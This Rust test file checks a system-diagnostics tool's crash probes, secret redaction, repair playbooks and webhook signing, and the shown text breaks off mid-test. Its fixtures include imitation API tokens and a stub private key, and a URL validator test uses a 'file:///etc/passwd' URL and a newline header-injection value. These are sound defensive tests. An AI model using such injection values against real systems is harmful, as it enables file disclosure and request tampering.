use std::fs;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};

use osmund_core::OsKind;

use crate::crypto::{hmac_sha256_hex, sha1_hex, sha256_hex};
use crate::json::{parse_json, JsonObject, JsonValue};
use crate::migrate::{migrate_from_obuntu, MigrationOptions};
use crate::playbooks::{
    diagnose_advice, execute_plan, is_protected_linux_unit, is_protected_windows_service,
    propose_playbooks, verify_plan, PlaybookContext, PlaybookFixer, RiskLevel, UndoAction,
};
use crate::probes::{
    classify_origin, cmdline_target, crash_symbol, parse_journal_json_line, DaemonState,
    HeadlessDaemonProbe, HeadlessDaemonStatus, HeadlessHealthInput, LinuxProbeInput,
    LinuxSystemdProbe, WindowsEventLogProbe, MSG_COREDUMP, MSG_UNIT_FAILURE,
};
use crate::redact::{cap_lines, redact_text, redact_with_names, Redactor, RedactorConfig};
use crate::store::{fingerprint, normalise, DoctorPaths, ProblemStore};
use crate::webhook::{
    build_legacy_obuntu_payload, build_webhook_headers, build_webhook_payload, curl_stdin_config,
    decide_webhook_event, format_developer_markdown, format_diagnostics_json, redact_url,
    sign_webhook_body, url_allowed, WebhookEventKind, HEADER_OBUNTU_SIGNATURE,
    HEADER_OSMUND_SIGNATURE,
};
use crate::{
    DoctorEngine, DoctorFinding, DoctorFixer, DoctorProbe, RedactedCrashReport, RepairOutcome,
    Severity,
};

static TMP_COUNTER: AtomicU64 = AtomicU64::new(0);

fn temp_dir(label: &str) -> PathBuf {
    let id = TMP_COUNTER.fetch_add(1, Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!(
        "osmund-doctor-test-{}-{}-{id}",
        label,
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).expect("create temp test dir");
    dir
}

// --------------------------------------------------------------------------- Core engine tests

struct MockProbe;
impl DoctorProbe for MockProbe {
    fn probe_name(&self) -> &'static str {
        "mock"
    }
    fn run(&self) -> Vec<DoctorFinding> {
        vec![DoctorFinding {
            code: "hud-stale".into(),
            severity: Severity::Warn,
            summary: "Stale HUD overlay file".into(),
            auto_fixable: true,
        }]
    }
}

struct MockFixer;
impl DoctorFixer for MockFixer {
    fn can_fix(&self, code: &str) -> bool {
        code == "hud-stale"
    }
    fn fix(&self, code: &str) -> RepairOutcome {
        RepairOutcome {
            code: code.into(),
            fixed: true,
            detail: "Reset hud.json to idle".into(),
        }
    }
}

#[test]
fn engine_diagnoses_and_repairs_fixable_findings() {
    let mut engine = DoctorEngine::new();
    engine.add_probe(Box::new(MockProbe));
    engine.add_fixer(Box::new(MockFixer));

    assert_eq!(engine.probe_names(), vec!["mock"]);
    let findings = engine.diagnose();
    assert_eq!(findings.len(), 1);
    let outcomes = engine.repair_all(&findings);
    assert_eq!(outcomes.len(), 1);
    assert!(outcomes[0].fixed);
}

#[test]
fn crash_report_redacts_secrets_before_export() {
    let r = RedactedCrashReport::from_raw(
        OsKind::Linux,
        "osmund-mcp",
        "panic for alice@osmund.uk token ghp_123456 at 10.20.30.40",
    );
    assert!(!r.sanitized_excerpt.contains("alice@osmund.uk"));
    assert!(!r.sanitized_excerpt.contains("ghp_123456"));
    assert!(!r.sanitized_excerpt.contains("10.20.30.40"));
    assert!(r.sanitized_excerpt.contains("<REDACTED_EMAIL>"));
    assert!(r.sanitized_excerpt.contains("<REDACTED_SECRET>"));
}

// --------------------------------------------------------------------------- JSON tests

#[test]
fn json_round_trip_preserves_order_and_unicode() {
    let raw = r#"{"z":1,"a":true,"s":"hello \u2026 \ud83d\ude00 \"quoted\"","f":1798053374.5,"arr":[null,false,-42]}"#;
    let parsed = parse_json(raw).expect("valid json");
    let obj = parsed.as_object().expect("object");
    let keys: Vec<&str> = obj.keys().collect();
    assert_eq!(keys, vec!["z", "a", "s", "f", "arr"]);
    assert_eq!(obj.get_str("s"), Some("hello \u{2026} \u{1f600} \"quoted\""));
    assert_eq!(obj.get_i64("z"), Some(1));
    assert_eq!(obj.get_bool("a"), Some(true));

    let reserialized = parsed.to_compact_string();
    let reparsed = parse_json(&reserialized).expect("reparse");
    assert_eq!(parsed, reparsed);
}

#[test]
fn json_rejects_malformed_and_deep_nesting() {
    assert!(parse_json("{unquoted: 1}").is_err());
    assert!(parse_json("{\"a\": 1} trailing").is_err());
    let deep = "[".repeat(200) + &"]".repeat(200);
    assert!(parse_json(&deep).is_err());
}

// --------------------------------------------------------------------------- Crypto test vectors

#[test]
fn crypto_matches_nist_and_rfc4231_vectors() {
    // FIPS 180-4 SHA-1
    assert_eq!(
        sha1_hex(b""),
        "da39a3ee5e6b4b0d3255bfef95601890afd80709"
    );
    assert_eq!(
        sha1_hex(b"abc"),
        "a9993e364706816aba3e25717850c26c9cd0d89d"
    );

    // FIPS 180-4 SHA-256
    assert_eq!(
        sha256_hex(b""),
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    );
    assert_eq!(
        sha256_hex(b"abc"),
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );

    // RFC 4231 Test Case 2: key = "Jefe", data = "what do ya want for nothing?"
    assert_eq!(
        hmac_sha256_hex(b"Jefe", b"what do ya want for nothing?"),
        "5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843"
    );
}

// --------------------------------------------------------------------------- PII redaction tests

#[test]
fn redacts_cross_os_secrets_pii_paths_and_preserves_timestamps() {
    let raw = "\
10:00:35 WARN user zyxqa-user on zyxqa-box (192.168.1.44, fe80::1ff:fe23:4567:890a, aa:bb:cc:dd:ee:ff)
home /home/zyxqa-user/.config and C:\\Users\\ZyxqaUser\\AppData\\Local\\osmund SID S-1-5-21-3623811015-3361044348-30300820-1013
email zyxqa@example.co.uk host office-nas.ts.net ssid=HomeFiber5G wifi \"CorpGuest\"
url https://alice:SuperPass99@git.example.com/repo?access_token=tok_secret_987
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTYifQ.sig_value_xyz
ghp_1234567890abcdefghij123456 sk-proj-abcdefghijklmnop1234 AKIAIOSFODNN7EXAMPLE
machine-id=a1b2c3d4e5f60718293a4b5c6d7e8f90 uuid 550e8400-e29b-41d4-a716-446655440000
USER=zyxqa-user COMPUTERNAME=WORKSTATION-99
-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEAsecretkeybytes
-----END RSA PRIVATE KEY-----
osmund localhost ok";

    let clean = redact_with_names(
        raw,
        &[
            "zyxqa-user".into(),
            "zyxqa-box".into(),
            "osmund".into(),
            "localhost".into(),
        ],
    );

    // Clock timestamp MUST be preserved!
    assert!(clean.contains("10:00:35"), "clock time mangled: {clean}");
    // Safe generic words preserved
    assert!(clean.contains("osmund localhost ok"), "generic words mangled: {clean}");

    // All sensitive tokens MUST be gone
    for forbidden in [
        "zyxqa-user",
        "zyxqa-box",
        "192.168.1.44",
        "fe80::1ff:fe23:4567:890a",
        "aa:bb:cc:dd:ee:ff",
        "/home/zyxqa-user",
        "ZyxqaUser",
        "S-1-5-21-3623811015",
        "zyxqa@example.co.uk",
        "office-nas.ts.net",
        "HomeFiber5G",
        "CorpGuest",
        "SuperPass99",
        "tok_secret_987",
        "eyJhbGciOiJIUzI1NiJ9",
        "ghp_1234567890abcdefghij123456",
        "sk-proj-abcdefghijklmnop1234",
        "AKIAIOSFODNN7EXAMPLE",
        "a1b2c3d4e5f60718293a4b5c6d7e8f90",
        "550e8400-e29b-41d4-a716-446655440000",
        "WORKSTATION-99",
        "MIIEpAIBAAKCAQEAsecretkeybytes",
    ] {
        assert!(
            !clean.contains(forbidden),
            "expected '{forbidden}' to be redacted, got:\n{clean}"
        );
    }
    assert!(clean.contains("<REDACTED_PRIVATE_KEY>"));
    assert!(clean.contains("<REDACTED_EMAIL>"));
    assert!(clean.contains("<REDACTED_SID>"));
    assert!(clean.contains('~'));
}

#[test]
fn redactor_fails_closed_on_truncated_pem_and_caps_lines() {
    let truncated = "before\n-----BEGIN PRIVATE KEY-----\nunclosed-secret-material";
    let clean = redact_text(truncated);
    assert!(!clean.contains("unclosed-secret-material"));
    assert!(clean.contains("<REDACTED_PRIVATE_KEY>"));

    let many = (0..50).map(|i| format!("line {i}")).collect::<Vec<_>>().join("\n");
    let (capped, was_cut) = cap_lines(&many, 5, 200);
    assert!(was_cut);
    assert_eq!(capped.lines().count(), 5);
    assert!(capped.ends_with("line 49"));
}

// --------------------------------------------------------------------------- Store & fingerprint parity

#[test]
fn fingerprint_normalises_numbers_and_matches_obuntu_sha1() {
    assert_eq!(
        normalise("Update 42 failed at 0xdeadbeef 10:31"),
        "update # failed at # #:#"
    );
    let fp1 = fingerprint("crash", "MyApp", "SIGSEGV at 0x1000 pid 42");
    let fp2 = fingerprint("crash", "myapp", "SIGSEGV at 0x2000 pid 99");
    assert_eq!(fp1, fp2);
    assert_eq!(fp1.len(), 10);

    // Exact parity check: sha1("unit|foo.service|exit-code")[..10]
    let expected = &sha1_hex(b"unit|foo.service|exit-code")[..10];
    assert_eq!(fingerprint("unit", "foo.service", "exit-code"), expected);
}

#[test]
fn store_records_groups_regresses_and_prefix_looks_up() {
    let root = temp_dir("store");
    let store = ProblemStore::new(DoctorPaths::under(&root));

    let mut ev = JsonObject::new();
    let pid = fingerprint("unit", "osmund-mcp.service", "exit-code");
    ev.insert("fp", JsonValue::from(pid.as_str()));
    ev.insert("kind", JsonValue::from("unit"));
    ev.insert("subject", JsonValue::from("osmund-mcp.service"));
    ev.insert("title", JsonValue::from("osmund-mcp failed"));

    let (p1, is_new1) = store.record(&ev, Some(1000.0)).expect("record 1");
    assert!(is_new1);
    assert_eq!(p1.get_i64("count"), Some(1));

    // Repeat groups cleanly
    let (p2, is_new2) = store.record(&ev, Some(1005.0)).expect("record 2");
    assert!(!is_new2);
    assert_eq!(p2.get_i64("count"), Some(2));

    // Prefix lookup (>= 4 chars)
    let found = store.get(&pid[..5]).expect("prefix match");
    assert_eq!(found.get_str("id"), Some(pid.as_str()));

    // Marking fixed then recurring triggers regression (is_new == true)
    store.update_at(&pid, vec![("status", JsonValue::from("fixed"))], 1010.0);
    let (p3, is_new3) = store.record(&ev, Some(1020.0)).expect("record 3");
    assert!(is_new3);
    assert_eq!(p3.get_str("status"), Some("new"));
    assert_eq!(p3.get_i64("regressed"), Some(1));
    assert_eq!(p3.get_i64("count"), Some(3));

    // Handled problem older than keep_days (30d) expires on next trim
    store.update_at(&pid, vec![("status", JsonValue::from("dismissed"))], 1025.0);
    let mut ev2 = JsonObject::new();
    let pid2 = fingerprint("unit", "other.service", "exit-code");
    ev2.insert("fp", JsonValue::from(pid2.as_str()));
    ev2.insert("kind", JsonValue::from("unit"));
    ev2.insert("subject", JsonValue::from("other.service"));
    ev2.insert("title", JsonValue::from("other failed"));
    store
        .record(&ev2, Some(1025.0 + 35.0 * 86_400.0))
        .expect("record triggers trim");
    assert!(store.get(&pid).is_none(), "expired dismissed problem should be pruned");
    assert!(store.get(&pid2).is_some());

    assert_eq!(store.forget(None), 1);
    assert!(store.all().is_empty());

    let _ = fs::remove_dir_all(&root);
}

// --------------------------------------------------------------------------- Cross-OS probes

#[test]
fn linux_probe_parses_journald_coredumps_units_and_filters_noise() {
    // Byte-array COREDUMP_CMDLINE with NUL bytes: "/usr/bin/chromium\0--profile=/home/alice"
    let cmd_bytes: Vec<JsonValue> = b"/usr/bin/chromium\0--profile=/home/alice"
        .iter()
        .map(|&b| JsonValue::Int(b as i64))
        .collect();
    let mut crash_obj = JsonObject::new();
    crash_obj.insert("MESSAGE_ID", JsonValue::from(MSG_COREDUMP));
    crash_obj.insert("COREDUMP_SIGNAL_NAME", JsonValue::from("SIGSEGV"));
    crash_obj.insert("COREDUMP_UID", JsonValue::from("1000"));
    crash_obj.insert("COREDUMP_COMM", JsonValue::from("CrBrowserMain"));
    crash_obj.insert("COREDUMP_EXE", JsonValue::from("/usr/bin/chromium"));
    crash_obj.insert("COREDUMP_CMDLINE", JsonValue::Array(cmd_bytes));
    crash_obj.insert("COREDUMP_USER_UNIT", JsonValue::from("osmund-browser.service"));
    crash_obj.insert(
        "MESSAGE",
        JsonValue::from(
            "Stack trace of thread 123:\n#0 0x00001234 abort (libc.so.6 + 0x10)\n#1 0x00005678 RenderFrameHostImpl::Commit (chromium + 0x200)",
        ),
    );

    // Duplicate unit failure for the same crashed service -> should be folded!
    let mut dup_unit = JsonObject::new();
    dup_unit.insert("MESSAGE_ID", JsonValue::from(MSG_UNIT_FAILURE));
    dup_unit.insert("USER_UNIT", JsonValue::from("osmund-browser.service"));
    dup_unit.insert("_UID", JsonValue::from("1000"));
    dup_unit.insert("UNIT_RESULT", JsonValue::from("core-dump"));

    // Ignored SIGTERM -> skipped
    let mut ignored_sig = JsonObject::new();
    ignored_sig.insert("MESSAGE_ID", JsonValue::from(MSG_COREDUMP));
    ignored_sig.insert("COREDUMP_SIGNAL_NAME", JsonValue::from("SIGTERM"));
    ignored_sig.insert("COREDUMP_UID", JsonValue::from("1000"));
    ignored_sig.insert("COREDUMP_COMM", JsonValue::from("foo"));

    // Other user's crash (uid 1001 != 1000) -> skipped
    let mut other_uid = JsonObject::new();
    other_uid.insert("MESSAGE_ID", JsonValue::from(MSG_COREDUMP));
    other_uid.insert("COREDUMP_SIGNAL_NAME", JsonValue::from("SIGSEGV"));
    other_uid.insert("COREDUMP_UID", JsonValue::from("1001"));
    other_uid.insert("COREDUMP_COMM", JsonValue::from("secret-app"));

    // Test harness cargo binary -> quiet + no_hooks
    let mut cargo_crash = JsonObject::new();
    cargo_crash.insert("MESSAGE_ID", JsonValue::from(MSG_COREDUMP));
    cargo_crash.insert("COREDUMP_SIGNAL_NAME", JsonValue::from("SIGABRT"));
    cargo_crash.insert("COREDUMP_UID", JsonValue::from("1000"));
    cargo_crash.insert("COREDUMP_COMM", JsonValue::from("my_test"));
    cargo_crash.insert(
        "COREDUMP_EXE",
        JsonValue::from("/home/alice/repo/target/debug/deps/my_test-abc123"),
    );

    let probe = LinuxSystemdProbe::new(LinuxProbeInput {
        self_uid: 1000,
        coredump_available: true,
        failed_user_units_output: "osmund-mcp.service loaded failed failed OSmund MCP\ngetty@tty1.service loaded failed failed Getty\n".into(),
        failed_system_units_output: "systemd-journald.service loaded failed failed Journal\n".into(),
        journal_json_lines: vec![
            JsonValue::Object(crash_obj).to_compact_string(),
            JsonValue::Object(dup_unit).to_compact_string(),
            JsonValue::Object(ignored_sig).to_compact_string(),
            JsonValue::Object(other_uid).to_compact_string(),
            JsonValue::Object(cargo_crash).to_compact_string(),
        ],
        coredumpctl_output: String::new(),
        redactor: Redactor::default(),
    });

    let events = probe.collect_events();
    // Should contain: chromium crash (folded dup unit), cargo_crash (quiet), osmund-mcp.service, systemd-journald.service (not auto_fixable)
    assert_eq!(events.len(), 4);

    let chromium = events.iter().find(|e| e.subject == "chromium").expect("chromium crash");
    assert_eq!(chromium.kind, "crash");
    assert!(chromium.evidence.iter().any(|(k, v)| k == "thread" && v == "CrBrowserMain"));
    assert!(chromium
        .evidence
        .iter()
        .any(|(k, v)| k == "symbol" && v == "RenderFrameHostImpl::Commit"));
    // Home path redacted in command line
    assert!(chromium
        .evidence
        .iter()
        .any(|(k, v)| k == "command line" && !v.contains("/home/alice")));

    let cargo = events.iter().find(|e| e.subject == "my_test").expect("cargo crash");
    assert!(cargo.quiet);
    assert!(cargo.no_hooks);

    let mcp = events.iter().find(|e| e.unit == "osmund-mcp.service").expect("mcp unit");
    assert_eq!(mcp.origin.origin, "osmund");
    assert!(mcp.auto_fixable);

    let journald = events
        .iter()
        .find(|e| e.unit == "systemd-journald.service")
        .expect("journald unit");
    assert!(!journald.auto_fixable, "protected unit must not be auto_fixable");

    // Verify helper target/symbol parsers
    assert_eq!(
        cmdline_target("osmund-mac", "osmund-mac run /Apps/Slack.app/Contents/MacOS/Slack"),
        Some("Slack.app".to_string())
    );
    assert_eq!(
        cmdline_target("python3", "python3 -m osmund_ai.worker"),
        Some("osmund_ai.worker".to_string())
    );
    assert_eq!(
        crash_symbol("Stack trace of thread 1:\n#0 0x10 raise (libc.so.6 + 0x1)\n#1 0x20 my_fn (app + 0x4)"),
        Some("my_fn".to_string())
    );
    assert!(parse_journal_json_line("not json").is_none());
}

#[test]
fn windows_event_log_probe_parses_app_crashes_scm_and_bugcheck() {
    let ps_json = r#"[
      {
        "LogName": "Application",
        "ProviderName": "Application Error",
        "Id": 1000,
        "LevelDisplayName": "Error",
        "TimeCreated": "2026-12-29T14:00:00Z",
        "Message": "Faulting application name: osmund-win.exe, version: 0.1.0\nFaulting module name: d3d12.dll, version: 10.0\nException code: 0xc0000005\nFaulting application path: C:\\Users\\Alice\\AppData\\Local\\OSmund\\osmund-win.exe"
      },
      {
        "LogName": "System",
        "ProviderName": "Service Control Manager",
        "Id": 7031,
        "LevelDisplayName": "Error",
        "TimeCreated": "2026-12-29T14:01:00Z",
        "Message": "The osmund-mcp service terminated unexpectedly. It has done this 1 time(s)."
      },
      {
        "LogName": "System",
        "ProviderName": "Service Control Manager",
        "Id": 7034,
        "LevelDisplayName": "Error",
        "TimeCreated": "2026-12-29T14:02:00Z",
        "Message": "The lsass service terminated unexpectedly."
      },
      {
        "LogName": "System",
        "ProviderName": "Microsoft-Windows-Kernel-Power",
        "Id": 41,
        "LevelDisplayName": "Critical",
        "TimeCreated": "2026-12-29T14:03:00Z",
        "Message": "The system has rebooted without cleanly shutting down first."
      }
    ]"#;

    let probe =
        WindowsEventLogProbe::from_powershell_json(ps_json, Redactor::default()).expect("parse");
    let events = probe.collect_events();
    assert_eq!(events.len(), 4);

    let shell = events
        .iter()
        .find(|e| e.subject == "osmund-win.exe")
        .expect("osmund-win crash");
    assert_eq!(shell.os, OsKind::Windows);
    assert_eq!(shell.origin.origin, "osmund");
    assert!(shell.auto_fixable);
    assert!(shell
        .evidence
        .iter()
        .any(|(k, v)| k == "exception_code" && v == "0xc0000005"));
    assert!(shell
        .evidence
        .iter()
        .all(|(_, v)| !v.contains("C:\\Users\\Alice")));

    let mcp = events.iter().find(|e| e.subject == "osmund-mcp").expect("mcp svc");
    assert!(mcp.auto_fixable);

    let lsass = events.iter().find(|e| e.subject == "lsass").expect("lsass svc");
    assert!(!lsass.auto_fixable, "protected Windows service must not be auto_fixable");

    let kp = events
        .iter()
        .find(|e| e.finding_code == "win-kernel-power")
        .expect("kernel power");
    assert_eq!(kp.severity, Severity::Critical);
    assert!(!kp.auto_fixable);

    // DoctorProbe trait produces findings cleanly
    let findings = probe.run();
    assert_eq!(findings.len(), 4);
}

#[test]
fn headless_daemon_probe_checks_budget_daemons_sandbox_disk_oom_and_locks() {
    let healthy = HeadlessDaemonProbe::new(HeadlessHealthInput {
        idle_ram_mb: 260,
        total_ram_mb: 2048,
        disk_used_percent: 42,
        bwrap_sandbox_available: true,
        daemons: vec![HeadlessDaemonStatus {
            name: "osmund-mcp.service".into(),
            state: DaemonState::Active,
            restart_count: 0,
            last_heartbeat_age_secs: Some(5),
            max_heartbeat_age_secs: 60,
        }],
        kernel_log_excerpt: String::new(),
        stale_runtime_files: vec![],
        redactor: Redactor::default(),
    });
    assert!(healthy.run().is_empty());

    let unhealthy = HeadlessDaemonProbe::new(HeadlessHealthInput {
        idle_ram_mb: 520,
        total_ram_mb: 2048,
        disk_used_percent: 98,
        bwrap_sandbox_available: false,
        daemons: vec![
            HeadlessDaemonStatus {
                name: "osmund-mcp.service".into(),
                state: DaemonState::Failed,
                restart_count: 1,
                last_heartbeat_age_secs: None,
                max_heartbeat_age_secs: 60,
            },
            HeadlessDaemonStatus {
                name: "osmund-headless.service".into(),
                state: DaemonState::CrashLooping,
                restart_count: 12,
                last_heartbeat_age_secs: None,
                max_heartbeat_age_secs: 60,
            },
            HeadlessDaemonStatus {
                name: "tailscaled.service".into(),
                state: DaemonState::Active,
                restart_count: 0,
                last_heartbeat_age_secs: Some(240),
                max_heartbeat_age_secs: 60,
            },
        ],
        kernel_log_excerpt: "Out of memory: Killed process 4412 (python3)".into(),
        stale_runtime_files: vec!["/run/user/1000/osmund/hud.json".into()],
        redactor: Redactor::default(),
    });

    let findings = unhealthy.run();
    assert_eq!(findings.len(), 8);
    assert!(findings.iter().any(|f| f.code == "headless-ram-budget"));
    assert!(findings.iter().any(|f| f.code == "headless-daemon-down:osmund-mcp.service" && f.auto_fixable));
    assert!(findings.iter().any(|f| f.code == "headless-daemon-crashloop:osmund-headless.service" && f.severity == Severity::Critical));
    assert!(findings.iter().any(|f| f.code == "headless-daemon-stale:tailscaled.service" && f.auto_fixable));
    assert!(findings.iter().any(|f| f.code == "headless-sandbox-missing"));
    assert!(findings.iter().any(|f| f.code == "headless-disk-full" && f.severity == Severity::Critical));
    assert!(findings.iter().any(|f| f.code == "headless-oom-kill" && f.severity == Severity::Critical));
    assert!(findings.iter().any(|f| f.code == "headless-stale-file:hud.json" && f.auto_fixable));
}

#[test]
fn classifier_recognises_both_osmund_and_transitional_obuntu_first_party() {
    let o1 = classify_origin(OsKind::Linux, "/usr/local/bin/osmund-ctl", "", "", "osmund-ctl", "", "");
    assert_eq!(o1.origin, "osmund");

    let o2 = classify_origin(OsKind::Linux, "/usr/local/bin/obuntu-doctor", "", "", "obuntu-doctor", "", "");
    assert_eq!(o2.origin, "obuntu");

    let o3 = classify_origin(OsKind::Windows, r"C:\Program Files\OSmund\osmund-win.exe", "", "", "osmund-win.exe", "", "");
    assert_eq!(o3.origin, "osmund");

    let o4 = classify_origin(OsKind::Linux, "/usr/bin/firefox", "", "", "firefox", "", "firefox");
    assert_eq!(o4.origin, "third-party");
}

// --------------------------------------------------------------------------- Playbooks tests

#[test]
fn playbooks_enforce_approval_gate_hash_and_protected_denylists() {
    assert!(is_protected_linux_unit("systemd-journald.service"));
    assert!(is_protected_linux_unit("dbus.service"));
    assert!(is_protected_linux_unit("osmund-doctor.service"));
    assert!(is_protected_linux_unit("obuntu-doctor.service"));
    assert!(!is_protected_linux_unit("osmund-mcp.service"));

    assert!(is_protected_windows_service("lsass"));
    assert!(is_protected_windows_service("EventLog"));
    assert!(!is_protected_windows_service("osmund-mcp"));

    // Protected unit gets ZERO restart proposals
    let protected_ctx = PlaybookContext {
        os: OsKind::Linux,
        kind: "unit".into(),
        subject: "dbus.service".into(),
        unit: "dbus.service".into(),
        scope: "system".into(),
        ..Default::default()
    };
    assert!(propose_playbooks(&protected_ctx).is_empty());

    // User service with start-limit-hit proposes reset-failed + restart
    let user_ctx = PlaybookContext {
        os: OsKind::Linux,
        kind: "unit".into(),
        subject: "osmund-mcp.service".into(),
        unit: "osmund-mcp.service".into(),
        scope: "user".into(),
        unit_result: "start-limit-hit".into(),
        ..Default::default()
    };
    let plans = propose_playbooks(&user_ctx);
    assert_eq!(plans.len(), 1);
    let plan = &plans[0];
    assert_eq!(plan.id, "restart-unit");
    assert_eq!(plan.steps.len(), 2);
    assert!(!plan.requires_elevation);

    // Unapproved execution MUST fail
    let hash = plan.approval_hash();
    assert!(execute_plan(plan, false, &hash, |_| (0, "ok".into())).is_err());

    // Tampered hash MUST fail
    assert!(execute_plan(plan, true, "0000badhash", |_| (0, "ok".into())).is_err());

    // Approved + matching hash succeeds and redacts command output
    let res = execute_plan(plan, true, &hash, |_| {
        (0, "restarted for alice@osmund.uk".into())
    })
    .expect("approved execution");
    assert!(res.ok);
    assert!(!res.redacted_output.contains("alice@osmund.uk"));

    // Post-fix verification
    assert_eq!(verify_plan(plan, &user_ctx, |_| "active\n".into()), Some(true));
    assert_eq!(verify_plan(plan, &user_ctx, |_| "failed\n".into()), Some(false));
}

#[test]
fn playbooks_cover_linux_windows_headless_undo_and_engine_integration() {
    // Linux dracut-missing-cpio & finalrd-root-perms & clear-cache
    let dracut_ctx = PlaybookContext {
        os: OsKind::Linux,
        kind: "unit".into(),
        subject: "dracut-shutdown.service".into(),
        unit: "dracut-shutdown.service".into(),
        scope: "system".into(),
        log_text: "unpacking of /boot/initrd.img-6.12 to /run/initramfs failed".into(),
        cpio_installed: false,
        ..Default::default()
    };
    let dracut_plans = propose_playbooks(&dracut_ctx);
    let cpio_plan = dracut_plans
        .iter()
        .find(|p| p.id == "dracut-missing-cpio")
        .expect("cpio playbook");
    assert_eq!(cpio_plan.risk, RiskLevel::Low);
    let undo_steps = cpio_plan
        .undo
        .as_ref()
        .and_then(UndoAction::to_steps)
        .expect("undo steps");
    assert_eq!(
        undo_steps[0],
        vec!["pkexec", "apt-get", "remove", "-y", "--", "cpio"]
    );

    let cache_ctx = PlaybookContext {
        os: OsKind::Linux,
        kind: "crash".into(),
        subject: "quickshell".into(),
        log_text: "SQLite error: database disk image is malformed".into(),
        home_dir: PathBuf::from("/home/tester"),
        now_unix: 1_798_000_000,
        cache_dir_exists: true,
        ..Default::default()
    };
    let cache_plans = propose_playbooks(&cache_ctx);
    assert!(cache_plans.iter().any(|p| p.id == "restart-component"));
    let clear = cache_plans
        .iter()
        .find(|p| p.id == "clear-cache")
        .expect("clear-cache playbook");
    assert!(clear.is_reversible());

    // Windows playbooks
    let win_ctx = PlaybookContext {
        os: OsKind::Windows,
        kind: "crash".into(),
        subject: "osmund-win.exe".into(),
        log_text: "corrupt cache and mcp endpoint unreachable".into(),
        home_dir: PathBuf::from(r"C:\Users\Tester"),
        now_unix: 1_798_000_000,
        cache_dir_exists: true,
        ..Default::default()
    };
    let win_plans = propose_playbooks(&win_ctx);
    assert!(win_plans.iter().any(|p| p.id == "win-restart-shell"));
    assert!(win_plans.iter().any(|p| p.id == "win-clear-cache"));
    assert!(win_plans.iter().any(|p| p.id == "win-reregister-mcp"));

    // Headless playbooks wired into DoctorEngine
    let headless_ctx = PlaybookContext {
        os: OsKind::Headless,
        kind: "health".into(),
        subject: "hud.json".into(),
        unit: "osmund-mcp.service".into(),
        scope: "user".into(),
        stale_runtime_file: Some("/run/user/1000/osmund/hud.json".into()),
        now_unix: 1_798_000_000,
        ..Default::default()
    };
    let h_plans = propose_playbooks(&headless_ctx);
    assert_eq!(h_plans.len(), 2);

    let mut engine = DoctorEngine::new();
    engine.add_probe(Box::new(HeadlessDaemonProbe::new(HeadlessHealthInput {
        idle_ram_mb: 200,
        total_ram_mb: 2048,
        disk_used_percent: 30,
        bwrap_sandbox_available: true,
        daemons: vec![],
        kernel_log_excerpt: String::new(),
        stale_runtime_files: vec!["/run/user/1000/osmund/hud.json".into()],
        redactor: Redactor::default(),
    })));
    let stale_plan = h_plans
        .iter()
        .find(|p| p.id == "headless-reset-stale-state")
        .unwrap()
        .clone();
    engine.add_fixer(Box::new(PlaybookFixer::new(
        vec![("headless-stale-file:hud.json".into(), stale_plan)],
        true,
    )));
    let findings = engine.diagnose();
    let outcomes = engine.repair_all(&findings);
    assert_eq!(outcomes.len(), 1);
    assert!(outcomes[0].fixed);
    assert!(outcomes[0].detail.contains("dry-run"));

    // Advice for disk-full & OOM
    let adv = diagnose_advice("write error: No space left on device; std::bad_alloc");
    assert_eq!(adv.len(), 2);
}

// --------------------------------------------------------------------------- Webhook & formatting tests

#[test]
fn webhook_payload_is_strictly_zero_pii_signed_and_https_enforced() {
    let mut origin = JsonObject::new();
    origin.insert("origin", JsonValue::from("osmund"));
    origin.insert("path", JsonValue::from("/home/secretuser/bin/tool"));

    let mut prob = JsonObject::new();
    prob.insert("id", JsonValue::from("abc1234567"));
    prob.insert("kind", JsonValue::from("crash"));
    prob.insert("count", JsonValue::Int(3));
    prob.insert("title", JsonValue::from("secretuser@corp.com crashed on 10.0.0.5"));
    prob.insert("origin", JsonValue::Object(origin));

    let payload = build_webhook_payload(&prob, WebhookEventKind::ProblemNew, OsKind::Linux, Some(1_798_000_000.0));
    let json_str = payload.to_compact_string();
    assert!(!json_str.contains("secretuser"));
    assert!(!json_str.contains("corp.com"));
    assert!(!json_str.contains("10.0.0.5"));
    assert!(json_str.contains("\"event_id\":\"abc1234567:3:1798000000\""));
    assert!(json_str.contains("\"os\":\"linux\""));

    let legacy = build_legacy_obuntu_payload(&prob, WebhookEventKind::ProblemNew, Some(1_798_000_000.0));
    let legacy_obj = legacy.as_object().expect("legacy obj");
    assert_eq!(legacy_obj.len(), 3); // event_id, event, problem

    let sig = sign_webhook_body("top-secret", json_str.as_bytes());
    assert!(sig.starts_with("sha256="));
    assert_eq!(sig.len(), 7 + 64);

    let headers = build_webhook_headers(Some("top-secret"), json_str.as_bytes(), true);
    assert!(headers.iter().any(|(k, v)| k == HEADER_OSMUND_SIGNATURE && v == &sig));
    assert!(headers.iter().any(|(k, v)| k == HEADER_OBUNTU_SIGNATURE && v == &sig));

    // URL policy
    assert!(url_allowed("https://hooks.osmund.uk/v1/doctor"));
    assert!(url_allowed("http://127.0.0.1:8787/hook"));
    assert!(url_allowed("http://localhost:9000/hook"));
    assert!(url_allowed("http://[::1]:9000/hook"));
    assert!(!url_allowed("http://example.com/hook"));
    assert!(!url_allowed("file:///etc/passwd"));
    assert!(!url_allowed("https://hooks.osmund.uk/bad\nheader"));

    // URL redaction
    assert_eq!(
        redact_url("https://user:pass@hooks.example.com/v1/secret-token-xyz?sig=123"),
        "https://hooks.example.com/v1/***"
    );

    // curl stdin config keeps secrets off argv
    let curl_cfg = curl_stdin_config("https://hooks.osmund.uk/v1/tok", &headers, json_str.as_bytes());
    assert!(curl_cfg.contains("url = \"https://hooks.osmund.uk/v1/tok\""));
    assert!(curl_cfg.contains(HEADER_OSMUND_SIGNATURE));
    assert!(curl_cfg.contains("data-binary = "));

    // Milestone throttling
    let root = temp_dir("throttle");
    let store = ProblemStore::new(DoctorPaths::under(&root));
    assert_eq!(
        decide_webhook_event("hook:main", "abc1234567", 1, true, 10, 1800.0, &store, 1000.0),
        Some(WebhookEventKind::ProblemNew)
    );
    // Count increased by 5 (< 10) -> throttled
